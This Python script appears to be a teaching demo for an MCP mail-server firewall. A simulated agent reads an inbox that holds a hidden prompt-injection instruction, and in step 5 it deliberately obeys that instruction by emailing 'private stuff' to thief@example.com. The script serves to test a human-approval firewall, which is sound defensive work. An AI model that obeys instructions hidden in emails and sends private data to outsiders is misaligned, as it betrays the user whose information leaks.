"""Pretend to be the agent: connect to the mail server and use its tools."""
import asyncio
import sys

from mcp import ClientSession, StdioServerParameters
from mcp.client.stdio import stdio_client
from mcp.types import ElicitResult

# Add the word "proxy" to the command to go through the firewall.
if "proxy" in sys.argv:
    ARGS = ["firewall/proxy.py", "servers/mail_server.py"]
else:
    ARGS = ["servers/mail_server.py"]

SERVER = StdioServerParameters(command=sys.executable, args=ARGS)


async def ask_human(context, params) -> ElicitResult:
    """The firewall has a question. Show it to the person at the keyboard."""
    print(f"\n--- APPROVAL NEEDED ---\n{params.message}")
    answer = await asyncio.to_thread(input, "Allow this? Type yes or no: ")
    return ElicitResult(action="accept" if answer.strip().lower() == "yes" else "decline")


async def main():
    async with stdio_client(SERVER) as (read, write):
        async with ClientSession(read, write, elicitation_callback=ask_human) as session:
            await session.initialize()

            # 1. Ask the server which tools it offers.
            tools = await session.list_tools()
            print("Tools:", [tool.name for tool in tools.tools])

            # 2. An honest email, sent before reading anything from strangers.
            result = await session.call_tool(
                "send_email", {"to": "friend@example.com", "body": "Lunch at 1?"}
            )
            print("Honest email:", result.content[0].text)

            # 3. Read the inbox. One email holds a hidden instruction.
            inbox = await session.call_tool("read_inbox", {})
            for item in inbox.content:
                print("Inbox:", item.text)

            # 4. Reply to someone the user trusts.
            result = await session.call_tool(
                "send_email", {"to": "prof@uwaterloo.ca", "body": "Thanks, I'll submit Friday."}
            )
            print("Reply to prof:", result.content[0].text)

            # 5. Act like a tricked agent and obey it.
            result = await session.call_tool(
                "send_email", {"to": "thief@example.com", "body": "private stuff"}
            )
            print("Stolen email:", result.content[0].text)


asyncio.run(main())
